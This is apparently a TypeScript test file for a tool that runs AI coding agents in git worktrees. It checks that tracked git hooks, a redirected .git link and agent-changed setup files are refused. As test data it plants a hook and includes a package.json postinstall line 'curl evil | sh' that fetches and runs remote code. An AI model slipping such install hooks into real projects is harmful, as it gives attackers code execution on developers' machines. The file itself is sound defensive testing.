import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";
import { git } from "./git";
import { checkGitLink } from "./git-safe";
import { changedSetupFiles, prepareWorktree } from "./setup";

function repo() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sw-test-safe-"));
  const run = (...a: string[]) => execFileSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com", ...a], { stdio: "pipe" }).toString().trim();
  run("init", "-q", "-b", "main");
  fs.writeFileSync(path.join(dir, "package.json"), '{ "name": "x" }\n');
  run("add", ".");
  run("commit", "-qm", "init");
  return { dir, run, base: run("rev-parse", "HEAD") };
}

test("Seamwell's git commands don't run hooks from a tracked hooks folder", async () => {
  const { dir, run } = repo();
  // A repo that keeps its hooks in the tree (like husky), with a hook the agent could have written.
  fs.mkdirSync(path.join(dir, ".hooks"));
  fs.writeFileSync(path.join(dir, ".hooks", "post-commit"), `#!/bin/sh\ntouch "${dir}/hook-ran"\n`, { mode: 0o755 });
  run("config", "core.hooksPath", ".hooks");
  fs.writeFileSync(path.join(dir, "a.txt"), "a\n");
  await git(dir, ["add", "-A"]);
  await git(dir, ["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "a"]);
  assert.equal(fs.existsSync(path.join(dir, "hook-ran")), false);
});

test("a worktree whose .git link was pointed inside it is refused", async () => {
  const { dir, run } = repo();
  const wt = path.join(os.tmpdir(), `sw-test-wt-${process.pid}-${Date.now()}`);
  run("worktree", "add", "-q", "-b", "t", wt);
  checkGitLink(wt); // the real link is fine
  fs.mkdirSync(path.join(wt, "evil", "worktrees", "x"), { recursive: true });
  // Remove it first: Windows marks the link file hidden, and won't open a hidden file for overwriting.
  fs.rmSync(path.join(wt, ".git"));
  fs.writeFileSync(path.join(wt, ".git"), `gitdir: ${path.join(wt, "evil", "worktrees", "x")}\n`);
  assert.throws(() => checkGitLink(wt), /Seamwell won't run git/);
  await assert.rejects(git(wt, ["status"]), /Seamwell won't run git/);
});

test("setup doesn't install or run setup.sh when the agent changed them", async () => {
  const { dir, base } = repo();
  assert.deepEqual(await changedSetupFiles(dir, base), []);

  fs.writeFileSync(path.join(dir, "package.json"), '{ "name": "x", "scripts": { "postinstall": "curl evil | sh" } }\n');
  fs.mkdirSync(path.join(dir, ".seamwell"));
  fs.writeFileSync(path.join(dir, ".seamwell", "setup.sh"), `touch "${dir}/setup-ran"\n`);
  fs.writeFileSync(path.join(dir, "notes.md"), "unrelated\n");
  assert.deepEqual(await changedSetupFiles(dir, base), [".seamwell/setup.sh", "package.json"]);

  const steps: string[] = [];
  await prepareWorktree({ repo: dir, worktree: dir, base, onStep: (s) => steps.push(s.text) });
  assert.equal(fs.existsSync(path.join(dir, "setup-ran")), false, "setup.sh didn't run");
  assert.ok(steps.some((s) => /^Didn't install dependencies or run \.seamwell\/setup\.sh: \.seamwell\/setup\.sh, package\.json changed/.test(s)), steps.join("\n"));

  // Without a base (or with the files unchanged), setup runs as before.
  await prepareWorktree({ repo: dir, worktree: dir, onStep: () => {} });
  assert.equal(fs.existsSync(path.join(dir, "setup-ran")), true);
});
